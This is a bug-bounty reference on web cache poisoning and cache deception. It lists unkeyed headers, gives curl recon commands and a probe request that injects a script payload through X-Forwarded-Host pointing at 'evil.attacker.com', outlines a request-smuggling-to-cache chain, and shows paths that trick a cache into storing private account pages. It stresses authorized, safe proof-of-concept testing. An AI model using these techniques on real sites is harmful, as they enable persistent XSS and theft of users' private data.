# Web Cache Poisoning / Cache Deception — Deep Reference

> The bounty multiplier: turn a *transient* desync or an *unkeyed* input into a **persistent** malicious
> response served to **every** visitor of a sensitive page. The PayPal `/signin` chain (#488147 $18,900 →
> bypass #510152 $20,000, 2675▲, the #1 upvoted report in the corpus) is exactly this: smuggle/poison →
> stored XSS on the login page for all users.
>
> **⚠️ Never poison a shared production key real users hit. Always use a unique cache-buster so only YOUR
> key is affected; confirm `X-Cache: HIT` on your key, then stop and narrate the mass impact.**

---

## 0. CACHE MODEL IN 30 SECONDS

A cache stores a response under a **cache key** — normally `(method, host, path, querystring)` plus a few
headers listed in `Vary`. **Unkeyed inputs** = parts of the request that **change the response but are NOT in
the key**. If you can make a *poisoned* response and store it under a key a victim will request, every victim
gets your payload until the entry expires.

```
Keyed:   GET /page?x=1   Host: t           (these decide which stored entry to serve)
Unkeyed: X-Forwarded-Host: ...  X-Forwarded-Scheme: ...  X-Host: ...  Cookies (sometimes)
         → influence the response body/redirect but the cache ignores them when keying
```

---

## 1. CACHEABILITY RECON

```bash
# Is the response cached? Look for cache headers + repeat-request behavior.
curl -sI "https://TARGET/PATH?cb=1" | grep -iE 'cache-control|age|x-cache|cf-cache-status|x-served-by|vary|etag|expires'
#   X-Cache: HIT / MISS         (Fastly/Varnish/Akamai/CloudFront)
#   cf-cache-status: HIT        (Cloudflare)
#   Age: <rising number>        (a shared cache is holding it)
#   Vary: <list>                (these headers ARE keyed; everything else is fair game)
```
Send the same URL twice; a `MISS` then `HIT` (or rising `Age`) = cached. Static assets, error pages,
redirects, and surprisingly **login/home pages** are common cacheable targets.

---

## 2. UNKEYED-INPUT POISONING (no desync needed)

1. **Find a header that changes the response** but is **not** keyed. Common culprits:
```
X-Forwarded-Host          → often reflected into absolute URLs / <base>/redirects
X-Forwarded-Scheme/-Proto → flips http/https → can break/redirect resources
X-Host / X-Forwarded-Server / X-Original-URL / X-Rewrite-URL
X-Forwarded-For           → sometimes reflected in error pages
Forwarded: host=...
```
2. **Probe** (with a cache-buster so you don't touch the real key):
```
GET /?cb=POISON-ME-7f3a HTTP/1.1
Host: TARGET
X-Forwarded-Host: evil.attacker.com"><script>alert(document.domain)</script>
```
3. If the response **reflects** `evil.attacker.com...` into a URL/attribute AND the response is **cacheable**,
   re-request the same `?cb=POISON-ME-7f3a` **without** the header → if the payload **still comes back with
   `X-Cache: HIT`**, the poison is stored. **Confirmed.**

**Tool: Burp Param Miner** → "Guess headers" (finds reflected unkeyed headers) and "Guess cache key" (tells
you which inputs are keyed). This is the fastest path to the PayPal-style finding.

### Cache-key normalization tricks (when the obvious header is keyed)
```
Host with port:        Host: TARGET:80   (some caches key host-without-port → poison)
Duplicate params:      ?cb=x&cb=evil      (key uses 1st, app uses 2nd → unkeyed value)
Fat GET (body on GET): GET with a body the app reads but the key ignores
Encoded path:          /%2F /;jsessionid=  /index.html vs /  (path normalization mismatch)
Case/trailing slash:   /Page vs /page,  /path/ vs /path
```

---

## 3. SMUGGLE → POISON (the desync × cache chain — PayPal class)

When the response itself isn't directly poisonable, **smuggle** a request whose *response* lands in the cache
under a victim's URL key:

```
1. Confirm a desync (references/desync-detection.md).
2. Smuggle a request to a path that returns an attacker-influenced response (a redirect to attacker JS,
   or a body containing your script), but arrange the BACK-END to associate that response with the cache
   key of a SENSITIVE cacheable URL (e.g. /signin's static shell / a JS chunk it loads).
3. The shared cache stores [victim-key] -> [your malicious response].
4. Every visitor of [victim-key] is served stored XSS — persistent, origin-trusted.
```
PoC-safe version: do the smuggle so the poisoned key is your **own cache-buster** URL, prove the malicious
response is served from cache on that key, then describe how the same primitive targets `/signin`. Do **not**
poison the live `/signin` key that real users load.

---

## 4. CACHE DECEPTION (the inverse — steal, don't serve)

Trick the cache into **storing a victim's authenticated/private response** under a path *you* can then read.
```
Victim visits:  /account/settings/nonexistent.css     (app serves their private /account/settings page,
                                                        cache sees ".css" → caches it as a static asset)
Attacker visits same /account/settings/nonexistent.css → served the victim's cached private response.
```
Test extensions/paths the cache treats as static but the app ignores: `.css .js .jpg .ico /robots.txt`
appended, or `;.css`, `%0a.css`, `/..%2f`. **Safe PoC**: use TWO of your own accounts (your "victim" B), never
a real user. Confirm the private data of account B leaks to account A via the cached path.

---

## 5. STORED-XSS PERSISTENCE (why this is Critical, not Medium)

Reflected XSS needs the victim to click your link. **Cache-poisoned** XSS needs nothing — the victim just
visits the normal, trusted page (e.g. `paypal.com/signin`) and your script runs in that origin. That
"every visitor, no interaction, trusted origin" property is what makes these the top-paying reports. Always
target the **most sensitive cacheable page** (login, account, payment) for impact framing.

---

## 6. SAFE-POC CHECKLIST

```
[ ] Used a unique cache-buster key (?cb=RANDOM) — never the real shared key.
[ ] Confirmed cacheable: MISS→HIT or rising Age on that key.
[ ] Confirmed poison persists: payload returns on a fresh request WITHOUT the malicious header, X-Cache: HIT.
[ ] Payload is benign (alert(document.domain)) — no real exfiltration, no real user touched.
[ ] (Deception) used only attacker-owned accounts A and B.
[ ] Wrote impact as "persists stored XSS on <sensitive page> for all visitors" — proven mechanism, narrated scale.
```

---

## 7. REAL-REPORT CALLOUTS

- **PayPal /signin (488147, $18,900; 510152, $20,000 / 2675▲)** — stored XSS on the **login page** via cache
  poisoning, then a bypass re-enabling it. The canonical smuggle/poison → persistent-XSS chain; study both.
- **Cloudflare Transform Rules (1478633, $6,000)** — edge-config manipulation that can feed forwarded-request
  / cache anomalies.
- Pair with `references/desync-detection.md` (the smuggle) and `references/crlf-injection.md` (header/`Vary`
  injection feeding the cache key).
